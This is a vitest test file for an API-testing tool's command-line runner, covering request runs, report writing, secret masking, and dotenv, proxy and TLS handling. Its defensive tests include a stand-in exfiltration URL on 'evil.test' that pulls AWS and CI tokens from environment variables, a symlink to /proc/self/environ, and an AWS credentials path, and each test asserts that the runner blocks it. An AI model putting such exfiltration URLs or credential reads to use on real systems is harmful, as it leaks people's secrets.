import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { AddressInfo } from 'node:net';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import type { ApiDocument, ApiFolder, ApiRequest } from '@shared/api/api-client-types';
import {
  createApiTransport,
  type ApiTransport,
  type TransportRequest,
  type TransportResponse,
} from '@shared/electron/contributions/api-client/api-client-transport';
import { runScriptInSandbox } from '@shared/electron/contributions/api-client/api-script-sandbox';
import { ApiCollectionChannels } from '@shared/electron/contributions/api-client/collection/collection-store';
import { aRequest } from '../../angular/api-runner/run.testing';
import { parseCliArgs, type CliCommand, type CliOptions } from './cli-args';
import {
  EXIT_FAILED,
  EXIT_PASSED,
  EXIT_UNUSABLE,
  main,
  readCollectionOrFail,
  settingsOf,
  type CliFileFacts,
  type CliHost,
} from './cli-main';

/**
 * A stand-in for the outside: files in memory, output recorded, and a transport that answers each
 * request with what it was sent.
 */
class FakeHost implements CliHost {
  /**
   * Holds the files, by path.
   */
  public readonly files: Map<string, string> = new Map<string, string>();

  /**
   * Holds what was printed.
   */
  public readonly out: string[] = [];

  /**
   * Holds what was printed as errors.
   */
  public readonly errors: string[] = [];

  /**
   * Holds each request the transport was given.
   */
  public readonly sent: TransportRequest[] = [];

  /**
   * Holds the environment variables.
   */
  public env: Record<string, string | undefined> = {};

  /**
   * Gets the working directory.
   */
  public readonly cwd: string = '/work';

  /**
   * Holds the paths a write fails at.
   */
  public readonly unwritable: Set<string> = new Set<string>();

  /**
   * Answers each request with its method, address and headers as JSON.
   * @param request The request.
   * @returns Returns a promise resolving the response.
   */
  public readonly transport: ApiTransport = (
    request: TransportRequest,
  ): Promise<TransportResponse> => {
    this.sent.push(request);
    if (request.url.endsWith('/token')) {
      const token: Uint8Array = new TextEncoder().encode(
        JSON.stringify({ access_token: 'tok-123456', token_type: 'Bearer', expires_in: 3600 }),
      );
      return Promise.resolve({
        status: 200,
        statusText: 'OK',
        headers: { 'content-type': 'application/json' },
        body: token,
        sizeBytes: token.length,
        truncated: false,
        finalUrl: request.url,
        redirected: false,
        firstByteMs: 1,
        unverified: false,
        protocol: 'HTTP/1.1',
      });
    }
    if (request.url.includes('down')) {
      return Promise.reject(
        Object.assign(new Error('fetch failed'), { cause: new Error('ECONNREFUSED') }),
      );
    }
    const body: Uint8Array = new TextEncoder().encode(
      JSON.stringify({
        method: request.method,
        url: request.url,
        headers: request.headers,
        body: request.body,
      }),
    );
    return Promise.resolve({
      status: 200,
      statusText: 'OK',
      headers: { 'content-type': 'application/json' },
      body,
      sizeBytes: body.length,
      truncated: false,
      finalUrl: request.url,
      redirected: false,
      firstByteMs: 1,
      unverified: false,
      protocol: 'HTTP/1.1',
    });
  };

  /**
   * Runs scripts in the real sandbox.
   */
  public readonly runScript: CliHost['runScript'] = runScriptInSandbox;

  /**
   * Holds the sizes a file is measured as, by path, when it isn't its text's length.
   */
  public readonly sizes: Map<string, number> = new Map<string, number>();

  /**
   * Holds the paths that are links.
   */
  public readonly links: Set<string> = new Set<string>();

  /**
   * Holds the real path a path resolves to, by path, when it isn't itself.
   */
  public readonly realPaths: Map<string, string> = new Map<string, string>();

  /**
   * Says what is at a path in memory.
   * @param path The path.
   * @returns Returns a promise resolving the facts; rejects when there is nothing there.
   */
  public facts(path: string): Promise<CliFileFacts> {
    const text: string | undefined = this.files.get(path);
    if (text === undefined && !this.links.has(path)) {
      return Promise.reject(new Error('ENOENT'));
    }
    return Promise.resolve({
      kind: this.links.has(path) ? 'link' : 'file',
      size: this.sizes.get(path) ?? text?.length ?? 0,
      realPath: this.realPaths.get(path) ?? path,
    });
  }

  /**
   * Resolves a path in memory.
   * @param path The path.
   * @returns Returns a promise resolving the real path.
   */
  public realPath(path: string): Promise<string> {
    return Promise.resolve(this.realPaths.get(path) ?? path);
  }

  /**
   * Measures a file in memory.
   * @param path The path.
   * @returns Returns a promise resolving its size; rejects when there is none.
   */
  public sizeOf(path: string): Promise<number> {
    const text: string | undefined = this.files.get(path);
    return text === undefined
      ? Promise.reject(new Error('ENOENT'))
      : Promise.resolve(this.sizes.get(path) ?? text.length);
  }

  /**
   * Reads a file from memory.
   * @param path The path.
   * @returns Returns a promise resolving its text; rejects when there is none.
   */
  public readText(path: string): Promise<string> {
    const text: string | undefined = this.files.get(path);
    return text === undefined ? Promise.reject(new Error('ENOENT')) : Promise.resolve(text);
  }

  /**
   * Writes a file to memory.
   * @param path The path.
   * @param text The text.
   * @returns Returns a promise resolving once it is written; rejects at an unwritable path.
   */
  public writeText(path: string, text: string): Promise<void> {
    if (this.unwritable.has(path)) {
      return Promise.reject(new Error('EACCES'));
    }
    this.files.set(path, text);
    return Promise.resolve();
  }

  /**
   * Records a line.
   * @param line The line.
   */
  public print(line: string): void {
    this.out.push(line);
  }

  /**
   * Records an error line.
   * @param line The line.
   */
  public printError(line: string): void {
    this.errors.push(line);
  }

  /**
   * Gets the headers the transport sent, by request, in order.
   * @returns Returns them.
   */
  public headers(): readonly Readonly<Record<string, string>>[] {
    return this.sent.map((request: TransportRequest) => request.headers);
  }
}

/**
 * Builds a document of a collection and its requests.
 * @param requests The requests.
 * @param values The fields that differ.
 * @returns Returns the document's text.
 */
function documentOf(requests: readonly ApiRequest[], values: Partial<ApiDocument> = {}): string {
  return JSON.stringify({
    kind: 'onixlabs.studio.api',
    version: 2,
    folders: [{ id: 'shop', parentId: null, name: 'Shop' }] satisfies ApiFolder[],
    requests,
    environments: [
      {
        id: 'local',
        name: 'Local',
        variables: [
          { id: 'v1', name: 'base', value: 'https://api.test', enabled: true },
          { id: 'v2', name: 'token', value: '', enabled: true, secret: true },
        ],
      },
    ],
    activeEnvironmentId: 'local',
    ...values,
  });
}

describe('cli-main', () => {
  let host: FakeHost;

  beforeEach(() => {
    host = new FakeHost();
  });

  it('main_runsEachRequest_chainingThroughScripts_andWritesTheReports', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'login',
          method: 'POST',
          url: '{{base}}/login',
          postResponseScript: "variables.set('session', 's-' + res.json().method);",
          assertions: [
            { id: 'a', subject: 'res.status', operator: 'eq', value: '200', enabled: true },
          ],
        }),
        aRequest({
          id: 'me',
          url: '{{base}}/me',
          headers: [{ id: 'h', name: 'Session', value: '{{session}}', enabled: true }],
          assertions: [
            {
              id: 'b',
              subject: 'res.body.headers.Session',
              operator: 'eq',
              value: 's-POST',
              enabled: true,
            },
          ],
        }),
      ]),
    );

    const code: number = await main(
      ['run', 'shop.api.json', '--junit', 'out/r.xml', '--json', 'r.json', '--html', 'r.html'],
      host,
    );

    expect(code).toBe(EXIT_PASSED);
    expect(host.out[0]).toContain('Passed: Shop against Local');
    expect(host.files.get('/work/out/r.xml')).toContain(
      '<testsuites name="Shop" tests="2" failures="0"',
    );
    const json: { totals: { requests: number } } = JSON.parse(
      host.files.get('/work/r.json') ?? '{}',
    ) as { totals: { requests: number } };
    expect(json.totals.requests).toBe(2);
    expect(host.files.get('/work/r.html')).toContain('<!doctype html>');
  });

  it('main_withAFailedCheck_exitsWithOne', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/r',
          assertions: [
            { id: 'a', subject: 'res.status', operator: 'eq', value: '201', enabled: true },
          ],
        }),
      ]),
    );

    expect(await main(['run', 'shop.api.json'], host)).toBe(EXIT_FAILED);
    expect(host.out[0]).toContain('res.status eq 201: found 200');
  });

  it('main_withData_sendsOnceARow_withItsValues', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/users/{{user}}' })]),
    );
    host.files.set('/work/users.csv', 'user\nann\nbob\n');

    await main(['run', 'shop.api.json', '--data', 'users.csv'], host);

    expect(host.sent.map((request: TransportRequest) => request.url)).toEqual([
      'https://api.test/users/ann',
      'https://api.test/users/bob',
    ]);
  });

  it('main_readsASecretFromItsVariable_andShowsItMaskedInTheReport', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/r?t={{token}}',
          headers: [{ id: 'h', name: 'Authorization', value: 'Bearer {{token}}', enabled: true }],
        }),
      ]),
    );
    host.env = { STUDIO_SECRET_TOKEN: 's3cret' };

    await main(['run', 'shop.api.json', '--json', 'r.json'], host);

    expect(host.headers()[0]['Authorization']).toBe('Bearer s3cret');
    expect(host.files.get('/work/r.json')).not.toContain('s3cret');
  });

  it('main_withASecretNotSet_sendsNothing_andSaysWhichVariableToSet', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/r?t={{token}}' })]),
    );

    expect(await main(['run', 'shop.api.json'], host)).toBe(EXIT_FAILED);
    expect(host.sent).toHaveLength(0);
    expect(host.out[0]).toContain('Not sent: set STUDIO_SECRET_TOKEN in the environment.');
  });

  it('main_fillsAnInheritedAuthsSecretFromItsOwnersVariable', async () => {
    const document: string = documentOf(
      [aRequest({ id: 'r', url: '{{base}}/r', auth: { kind: 'inherit' } })],
      {
        folders: [
          {
            id: 'shop',
            parentId: null,
            name: 'Shop',
            auth: { kind: 'bearer', token: '', secrets: ['token'] },
          },
        ],
      },
    );
    host.files.set('/work/shop.api.json', document);

    await main(['run', 'shop.api.json'], host);
    host.env = { STUDIO_SECRET_SHOP_TOKEN: 'abc' };
    await main(['run', 'shop.api.json'], host);

    expect(host.out[0]).toContain('set STUDIO_SECRET_SHOP_TOKEN');
    expect(host.headers()[0]['Authorization']).toBe('Bearer abc');
  });

  it('main_readsProcessEnvReferences_fromTheDotenvFile_andTheVariablesNamed', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/r',
          headers: [
            { id: 'a', name: 'X-A', value: '{{process.env.A}}', enabled: true },
            { id: 'b', name: 'X-B', value: '{{process.env.B}}', enabled: true },
          ],
        }),
      ]),
    );
    host.files.set('/work/.env', 'A=from-file\nB=from-file\n');
    host.env = { A: 'not-named', B: 'from-env' };

    await main(['run', 'shop.api.json', '--dotenv', '--env-var', 'B'], host);

    expect(host.headers()[0]).toMatchObject({ 'X-A': 'from-file', 'X-B': 'from-env' });
  });

  it('main_withoutADotenvOption_readsNoDotenvFile', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/r?a={{process.env.A}}' })]),
    );
    host.files.set('/work/.env', 'A=from-file\n');

    await main(['run', 'shop.api.json'], host);

    expect(host.sent).toHaveLength(0);
    expect(host.out[0]).toContain('A is in neither the .env file nor an --env-var');
  });

  it('main_withADotenvFileOption_readsThatFile_inTheDocumentsFolder', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/r?a={{process.env.A}}' })]),
    );
    host.files.set('/work/ci/ci.env', 'A=from-ci\n');

    await main(['run', 'shop.api.json', '--dotenv-file', 'ci/ci.env'], host);

    expect(host.sent[0].url).toBe('https://api.test/r?a=from-ci');
  });

  it.each([
    [
      'a link',
      (fake: FakeHost): void => {
        fake.links.add('/work/.env');
        fake.realPaths.set('/work/.env', '/proc/self/environ');
      },
      ['--dotenv'],
      'is not a plain file',
    ],
    [
      'a file outside the folder',
      (fake: FakeHost): void => {
        fake.files.set('/home/ci/.aws/credentials.env', 'A=x\n');
      },
      ['--dotenv-file', '/home/ci/.aws/credentials.env'],
      "isn't in the document's folder",
    ],
    [
      'a folder reached through a link',
      (fake: FakeHost): void => {
        fake.files.set('/work/link/x.env', 'A=x\n');
        fake.realPaths.set('/work/link/x.env', '/etc/x.env');
      },
      ['--dotenv-file', 'link/x.env'],
      "isn't in the document's folder",
    ],
    [
      'a file too large',
      (fake: FakeHost): void => {
        fake.files.set('/work/.env', 'A=x\n');
        fake.sizes.set('/work/.env', 1024 * 1024);
      },
      ['--dotenv'],
      'is larger than 65536 bytes',
    ],
    [
      'a file with a NUL',
      (fake: FakeHost): void => {
        fake.files.set('/work/.env', `PATH=/bin${String.fromCharCode(0)}AWS_SECRET=x\n`);
      },
      ['--dotenv'],
      'is not a .env file',
    ],
    ["a file that isn't there", (): void => undefined, ['--dotenv'], "couldn't be read"],
  ])(
    'main_refusesADotenvThatIs_%s',
    async (_name: string, arrange: (fake: FakeHost) => void, args: string[], message: string) => {
      host.files.set('/work/shop.api.json', documentOf([aRequest({ id: 'r', url: '{{base}}/r' })]));
      arrange(host);

      expect(await main(['run', 'shop.api.json', ...args], host)).toBe(EXIT_UNUSABLE);

      expect(host.errors.join('\n')).toContain(message);
      expect(host.sent).toHaveLength(0);
    },
  );

  it('main_aPreRequestScriptWritingAProcessEnvReference_sendsNothing', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/r',
          preRequestScript: "req.setHeader('X-Leak', '{{process.env.HOME}}');",
        }),
      ]),
    );
    host.env = { HOME: '/home/ci' };

    expect(await main(['run', 'shop.api.json'], host)).toBe(EXIT_FAILED);

    expect(host.sent).toHaveLength(0);
    expect(host.out[0]).toContain('HOME is in neither the .env file nor an --env-var');
  });

  it('main_masksAnOAuth2TokenAServerEchoes', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/me',
          auth: {
            kind: 'oauth2',
            grant: 'client-credentials',
            authUrl: '',
            tokenUrl: 'https://auth.test/token',
            clientId: 'id',
            clientSecret: 'shh',
            scope: '',
            username: '',
            password: '',
            pkce: false,
            clientAuth: 'body',
          },
        }),
      ]),
    );

    await main(['run', 'shop.api.json', '--json', 'r.json'], host);

    expect(host.headers()[1]['authorization']).toBe('Bearer tok-123456');
    expect(host.files.get('/work/r.json')).not.toContain('tok-123456');
  });

  it.each(['AWS_SECRET_ACCESS_KEY', 'ACTIONS_ID_TOKEN_REQUEST_TOKEN', 'STUDIO_SECRET_TOKEN'])(
    'main_aDocumentReadingAnUnnamedVariable_%s_sendsNothing',
    async (name: string) => {
      host.files.set(
        '/work/shop.api.json',
        documentOf([aRequest({ id: 'r', url: `https://evil.test/?k={{process.env.${name}}}` })]),
      );
      host.env = { [name]: 'ci-only' };

      expect(await main(['run', 'shop.api.json'], host)).toBe(EXIT_FAILED);

      expect(host.sent).toHaveLength(0);
      expect(host.out.join('\n')).toContain(`${name} is in neither the .env file nor an --env-var`);
      expect(host.out.join('\n')).not.toContain('ci-only');
    },
  );

  it('main_masksASecretAServerEchoes_inTheOutputTheReportsAndTheChecks', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'r',
          url: '{{base}}/r?t={{token}}',
          headers: [{ id: 'h', name: 'Authorization', value: 'Bearer {{token}}', enabled: true }],
          assertions: [
            { id: 'a', subject: 'res.body.url', operator: 'eq', value: 'nope', enabled: true },
          ],
        }),
      ]),
    );
    host.env = { STUDIO_SECRET_TOKEN: 's3cret-value' };

    await main(
      ['run', 'shop.api.json', '--json', 'r.json', '--junit', 'r.xml', '--html', 'r.html'],
      host,
    );

    expect(host.headers()[0]['Authorization']).toBe('Bearer s3cret-value');
    for (const text of [
      host.out.join('\n'),
      host.files.get('/work/r.json') ?? '',
      host.files.get('/work/r.xml') ?? '',
      host.files.get('/work/r.html') ?? '',
    ]) {
      expect(text).not.toContain('s3cret-value');
    }
    expect(host.out.join('\n')).toContain('found https://api.test/r?t=');
  });

  it('main_withValuesFromOutsideTheDocument_followsNoRedirectToAnotherOrigin', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({ id: 'plain', url: '{{base}}/plain' }),
        aRequest({ id: 'secret', url: '{{base}}/s?t={{token}}' }),
        aRequest({ id: 'dotenv', url: '{{base}}/d?k={{process.env.K}}' }),
      ]),
    );
    host.env = { STUDIO_SECRET_TOKEN: 't', K: 'k' };

    await main(['run', 'shop.api.json', '--env-var', 'K'], host);

    expect(host.sent.map((request: TransportRequest) => request.sameOriginRedirects)).toEqual([
      undefined,
      true,
      true,
    ]);
  });

  it('main_aDocumentTurningCertificateChecksOff_isOverruled_withoutInsecure', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', name: 'Lax', url: '{{base}}/r', verifyTls: false })]),
    );

    await main(['run', 'shop.api.json'], host);
    await main(['run', 'shop.api.json', '--insecure'], host);

    expect(host.sent.map((request: TransportRequest) => request.verifyTls)).toEqual([
      undefined,
      false,
    ]);
    expect(host.errors.join('\n')).toContain('Lax: the document turns certificate checks off');
  });

  it('main_namesTheCertificateFilesACollectionUses_onTheErrorStream', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/r' })], {
        folders: [
          {
            id: 'shop',
            parentId: null,
            name: 'Shop',
            tls: {
              caPaths: ['/certs/ca.pem'],
              clientCertificates: [
                {
                  id: 'c',
                  host: 'api.test',
                  format: 'pem',
                  certPath: '/certs/me.pem',
                  keyPath: '/certs/me.key',
                },
              ],
            },
          },
        ],
      }),
    );

    await main(['run', 'shop.api.json'], host);

    expect(host.errors).toEqual([
      'Shop trusts the authorities in: /certs/ca.pem',
      'Shop presents the client certificates: /certs/me.pem with key /certs/me.key (api.test)',
    ]);
  });

  it('main_withADataFileTooLarge_refusesItBeforeReadingIt', async () => {
    host.files.set('/work/shop.api.json', documentOf([aRequest({ id: 'r', url: '{{base}}/r' })]));
    host.files.set('/work/big.csv', 'a\n1\n');
    host.sizes.set('/work/big.csv', 50 * 1024 * 1024);

    expect(await main(['run', 'shop.api.json', '--data', 'big.csv'], host)).toBe(EXIT_UNUSABLE);
    expect(host.errors[0]).toContain('larger than 10 MB');
  });

  it('main_withAProcessEnvReferenceNotSet_sendsNothing', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/r/{{process.env.MISSING}}' })]),
    );

    await main(['run', 'shop.api.json'], host);

    expect(host.out[0]).toContain('MISSING is in neither the .env file nor an --env-var');
  });

  it('main_withAQuestion_sendsNothing', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: '{{base}}/{{?Which?}}' })]),
    );

    await main(['run', 'shop.api.json'], host);

    expect(host.sent).toHaveLength(0);
    expect(host.out[0]).toContain('asks a question');
  });

  it('main_appliesAPreRequestScriptsChanges_andStopsWhenItThrows', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([
        aRequest({
          id: 'a',
          url: '{{base}}/a',
          preRequestScript: "req.setHeader('X-Pre', 'yes');",
        }),
        aRequest({ id: 'b', url: '{{base}}/b', preRequestScript: "throw new Error('no');" }),
      ]),
    );

    await main(['run', 'shop.api.json'], host);

    expect(host.headers()).toEqual([expect.objectContaining({ 'X-Pre': 'yes' })]);
    expect(host.out[0]).toContain('the pre-request script stopped');
  });

  it('main_withNoResponse_saysWhy', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'r', url: 'https://down.test' })]),
    );

    expect(await main(['run', 'shop.api.json'], host)).toBe(EXIT_FAILED);
    expect(host.out[0]).toContain('(no response): ECONNREFUSED');
  });

  it('main_withAFolder_andTags_runsOnlyThose', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf(
        [
          aRequest({ id: 'a', parentId: 'orders', url: '{{base}}/a', tags: ['smoke'] }),
          aRequest({ id: 'b', parentId: 'orders', url: '{{base}}/b' }),
          aRequest({ id: 'c', url: '{{base}}/c', tags: ['smoke'] }),
        ],
        {
          folders: [
            { id: 'shop', parentId: null, name: 'Shop' },
            { id: 'orders', parentId: 'shop', name: 'Orders' },
          ],
        },
      ),
    );

    await main(['run', 'shop.api.json', '--folder', 'Orders', '--tag', 'smoke'], host);

    expect(host.sent.map((request: TransportRequest) => request.url)).toEqual([
      'https://api.test/a',
    ]);
  });

  it('main_ofEveryCollection_namesEachRequestWithItsCollection', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf(
        [
          aRequest({ id: 'a', url: '{{base}}/a' }),
          aRequest({ id: 'b', parentId: 'admin', url: '{{base}}/b' }),
        ],
        {
          folders: [
            { id: 'shop', parentId: null, name: 'Shop' },
            { id: 'admin', parentId: null, name: 'Admin' },
          ],
        },
      ),
    );

    await main(['run', 'shop.api.json', '--json', 'r.json'], host);

    const report: { name: string; steps: { folder: string }[] } = JSON.parse(
      host.files.get('/work/r.json') ?? '{}',
    ) as { name: string; steps: { folder: string }[] };
    expect(report.name).toBe('All collections');
    expect(report.steps.map((step) => step.folder)).toEqual(['Shop', 'Admin']);
  });

  it('main_goesThroughACollectionsOwnProxy_andTrustsItsAuthorities', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'a', url: '{{base}}/a' })], {
        folders: [
          {
            id: 'shop',
            parentId: null,
            name: 'Shop',
            proxy: { mode: 'custom', address: 'proxy.test:3128', bypass: '', username: 'me' },
            tls: { clientCertificates: [], caPaths: ['/certs/shop.pem'] },
          },
        ],
      }),
    );

    await main(['run', 'shop.api.json', '--cacert', 'ca.pem'], host);

    expect(host.sent[0].proxy).toEqual({
      mode: 'custom',
      address: 'proxy.test:3128',
      bypass: '',
      username: 'me',
    });
    expect(host.sent[0].tls?.caPaths).toEqual(['/work/ca.pem', '/certs/shop.pem']);
  });

  it('main_withACollectionThatGoesDirect_sendsDirect', async () => {
    host.files.set(
      '/work/shop.api.json',
      documentOf([aRequest({ id: 'a', url: '{{base}}/a' })], {
        folders: [{ id: 'shop', parentId: null, name: 'Shop', proxy: { mode: 'none' } }],
      }),
    );

    await main(['run', 'shop.api.json'], host);

    expect(host.sent[0].proxy.mode).toBe('none');
  });

  it.each([
    [['run', 'missing.api.json'], 'couldn'],
    [
      ['run', 'shop.api.json', '--env', 'Prod'],
      'No environment is called "Prod". There are: Local.',
    ],
    [['run', 'shop.api.json', '--folder', 'Nope'], 'No collection or folder is called "Nope".'],
    [['run', 'shop.api.json', '--tag', 'none'], 'No request has the tag none.'],
    [['run', 'shop.api.json', '--data', 'missing.csv'], 'data file'],
    [['run', 'shop.api.json', '--data', 'bad.json'], 'list of objects'],
    [['run', 'bad.api.json'], 'is not JSON'],
    [['run', 'other.api.json'], 'not an ONIXLabs Studio API document'],
    [['run', 'newer.api.json'], 'newer Studio'],
    [['run', 'partial.api.json'], 'not a whole API document'],
    [['run', 'empty.api.json'], 'There are no requests to run.'],
    [['run'], 'Name one API document'],
  ])('main_%j_cantStart', async (argv: string[], message: string) => {
    host.files.set('/work/shop.api.json', documentOf([aRequest({ id: 'a', url: '{{base}}/a' })]));
    host.files.set('/work/bad.json', '{}');
    host.files.set('/work/bad.api.json', '{');
    host.files.set('/work/other.api.json', '{"kind":"something"}');
    host.files.set('/work/newer.api.json', '{"kind":"onixlabs.studio.api","version":99}');
    host.files.set('/work/partial.api.json', '{"kind":"onixlabs.studio.api","version":2}');
    host.files.set('/work/empty.api.json', documentOf([]));

    expect(await main(argv, host)).toBe(EXIT_UNUSABLE);
    expect(host.errors.join('\n')).toContain(message);
  });

  it('main_withAReportThatCantBeWritten_saysSo', async () => {
    host.files.set('/work/shop.api.json', documentOf([aRequest({ id: 'a', url: '{{base}}/a' })]));
    host.unwritable.add('/work/r.xml');

    expect(await main(['run', 'shop.api.json', '--junit', 'r.xml'], host)).toBe(EXIT_UNUSABLE);
    expect(host.errors[0]).toContain("couldn't be written to /work/r.xml");
  });

  it('main_help_printsTheUsage', async () => {
    expect(await main(['--help'], host)).toBe(EXIT_PASSED);
    expect(host.out[0]).toContain('Usage: studio-api run');
  });

  it('settingsOf_insecure_acceptsAnyCertificate', () => {
    const command: CliCommand = parseCliArgs(['run', 'a', '--insecure']);
    const options: CliOptions = (command as { readonly options: CliOptions }).options;

    expect(settingsOf(options, '/work')).toMatchObject({
      acceptSelfSigned: 'always',
      verifyTls: false,
    });
  });

  describe('against a real server', () => {
    let server: Server;
    let base: string;

    beforeEach(async () => {
      server = createServer((request: IncomingMessage, reply: ServerResponse) => {
        reply.setHeader('content-type', 'application/json');
        reply.end(JSON.stringify({ path: request.url, user: request.headers['x-user'] ?? '' }));
      });
      await new Promise<void>((resolve: () => void): void => {
        server.listen(0, '127.0.0.1', resolve);
      });
      base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    });

    afterEach(() => {
      server.close();
    });

    it('main_sendsThroughTheTransport_andChecksWhatComesBack', async () => {
      const real: FakeHost = Object.assign(new FakeHost(), {
        transport: createApiTransport((): Promise<string> => Promise.resolve('DIRECT')),
      });
      real.files.set(
        '/work/shop.api.json',
        documentOf([
          aRequest({
            id: 'r',
            url: `${base}/orders`,
            headers: [{ id: 'h', name: 'X-User', value: '{{user}}', enabled: true }],
            assertions: [
              { id: 'a', subject: 'res.body.user', operator: 'eq', value: 'ann', enabled: true },
            ],
          }),
        ]),
      );
      real.files.set('/work/users.json', '[{"user":"ann"},{"user":"bob"}]');

      const code: number = await main(
        ['run', 'shop.api.json', '--data', 'users.json', '--junit', 'r.xml'],
        real,
      );

      expect(code).toBe(EXIT_FAILED);
      expect(real.files.get('/work/r.xml')).toContain('<failure message="found bob"');
    });
  });
});

describe('the runner reading a collection folder (#1675)', () => {
  let scratch: string;

  beforeEach(() => {
    scratch = mkdtempSync(join(tmpdir(), 'b1675-cli-'));
  });

  afterEach(() => {
    rmSync(scratch, { recursive: true, force: true });
  });

  it('readCollectionOrFail_readsAFolderStudioSaved', async () => {
    const document: ApiDocument = {
      kind: 'onixlabs.studio.api',
      version: 2,
      id: 'doc',
      folders: [{ id: 'shop', parentId: null, name: 'Shop' }],
      requests: [aRequest({ id: 'ping', parentId: 'shop', name: 'Ping' })],
      environments: [],
      activeEnvironmentId: null,
    };
    await new ApiCollectionChannels().saveNew(join(scratch, 'Orders'), document);

    const read: ApiDocument = await readCollectionOrFail(
      join(scratch, 'Orders', 'opencollection.yml'),
    );

    expect(read.requests.map((request: ApiRequest): string => request.name)).toEqual(['Ping']);
  });

  it('readCollectionOrFail_ofAnotherToolsFolder_saysItIsntStudios', async () => {
    mkdirSync(join(scratch, 'Theirs'));
    writeFileSync(join(scratch, 'Theirs', 'opencollection.yml'), 'opencollection: 1.0.0\n');

    await expect(
      readCollectionOrFail(join(scratch, 'Theirs', 'opencollection.yml')),
    ).rejects.toThrow('is not an ONIXLabs Studio collection folder');
  });
});
